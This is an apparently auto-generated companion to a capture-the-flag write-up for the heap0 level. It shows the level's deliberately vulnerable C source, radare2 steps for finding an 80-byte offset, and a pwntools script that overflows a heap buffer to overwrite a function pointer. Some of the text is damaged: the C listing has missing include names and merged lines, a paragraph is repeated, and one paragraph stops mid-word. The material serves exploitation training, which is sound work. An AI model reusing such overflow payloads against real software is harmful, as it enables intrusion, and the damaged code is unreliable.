# heap0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-401EBC3AD3FDFBB3`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/heap/heap-overflow/heap0.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/heap/heap-overflow/heap0.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

So let's analyse what it does: Allocates two chunks on the heap Sets the fp variable of chunk f to the address of nowinner Copies the first command-line argument to the name variable of the chunk d Runs whatever the fp variable of f points at The weakness here is clear - it runs a random address on the heap. Our input is copied there after the value is set and there's no bound checking whatsoever, so we can overrun it easily.

## Concept

So let's analyse what it does: Allocates two chunks on the heap Sets the fp variable of chunk f to the address of nowinner Copies the first command-line argument to the name variable of the chunk d Runs whatever the fp variable of f points at The weakness here is clear - it runs a random address on the heap. Our input is copied there after the value is set and there's no bound checking whatsoever, so we can overrun it easily.

## Objective

Reproduce the documented solution for heap0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source
- Regular Execution
- Working out the Offset
- Exploit

## Tools

python, pwntools, radare2

## Phases

### exploitation: Source

Luckily it gives us the source:

```c
#include 
#include 
#include 
#include 
#include 

struct data {
  char name[64];
};

struct fp {
  void (*fp)();
  char __pad[64 - sizeof(unsigned long)];
};

void winner() {
  printf("Congratulations, you have passed this level\n");
}

void nowinner() {
  printf(
      "level has not been passed - function pointer has not been "
      "overwritten\n");
}

int main(int argc, char **argv) {
  struct data *d;
  struct fp *f;

  if (argc fp = nowinner;

  strcpy(d->name, argv[1]);

  printf("data is at %p, fp is at %p, will be calling %p\n", d, f, f->fp);
  fflush(stdout);

  f->fp();

  return 0;
}
```

### analysis: Regular Execution

Let's check out the heap in normal conditions. We'll break right after the strcpy and see how it looks. If we want, we can check the contents. So, we can see that the function address is there, after our input in memory. Let's work out the offset.

```bash
r2 -d -A heap0 AAAAAAAAAAAA            <== that's just a parameter
s main; pdf
[...]
0x0040075d      e8fefdffff     call sym.imp.strcpy         ; char *strcpy(char *dest, const char *src)
0x00400762      488b45f8       mov rax, qword [var_8h]
[...]
```

**Expected:** [0x004006f8]> db 0x00400762
[0x004006f8]> dc
hit breakpoint at: 0x400762

### analysis: Working out the Offset

Since we want to work out how many characters we need until the pointer, I'll just use a De Bruijn Sequence. Let's break on and after the strcpy. That way we can check the location of the pointer then immediately read it and calculate the offset. So, the chunk with the pointer is located at 0x2493060. Let's continue until the next breakpoint. radare2 is nice enough to tell us we corrupted the data. Let's analyse the chunk again. Notice we overwrote the size field, so the chunk is much bigger. Bu

```bash
r2 -d -A heap0 AAABAACAADAAE...
```

**Expected:** $ ragg2 -P 200 -r
...
[0x004006f8]> db 0x0040075d
[0x004006f8]> db 0x00400762
[0x004006f8]> dc
hit breakpoint at: 0x40075d
...
[0x0040075d]> dc
hit breakpoint at: 0x400762
...
[0x00400762]> wopO 0x6441416341416241
80

### exploitation: Exploit

{% hint style="info" %} We need to remove the null bytes because argv doesn't allow them {% endhint %}

```python
from pwn import *

elf = context.binary = ELF('./heap0')

payload = (b'A' * 80 + flat(elf.sym['winner'])).replace(b'\x00', b'')

p = elf.process(argv=[payload])

print(p.clean().decode('latin-1'))
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/heap/heap-overflow/heap0.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/heap/heap-overflow/heap0.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
